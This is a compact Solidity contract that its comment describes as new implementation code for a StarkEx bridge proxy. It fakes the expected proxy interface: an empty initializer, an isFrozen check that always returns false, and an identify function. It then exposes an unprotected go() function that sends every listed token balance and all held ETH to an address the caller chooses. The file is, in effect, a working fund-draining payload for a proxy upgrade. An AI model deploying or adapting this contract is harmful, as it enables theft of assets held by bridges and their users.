// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;
interface IT{function transfer(address,uint256) external; function balanceOf(address) external view returns(uint256);}
// new code for a StarkEx bridge proxy: starts, says it isn't frozen, pays out
contract X{ function initialize(bytes calldata) external {} function isFrozen() external pure returns(bool){return false;} function identify() external pure returns(string memory){return "X";}
 function go(address[] calldata t,address to) external { for(uint i;i<t.length;i++){uint b=IT(t[i]).balanceOf(address(this)); (bool ok,)=t[i].call(abi.encodeWithSelector(IT.transfer.selector,to,b)); ok; } if(address(this).balance>0){(bool k,)=to.call{value:address(this).balance}("");require(k);} } receive() external payable{} }
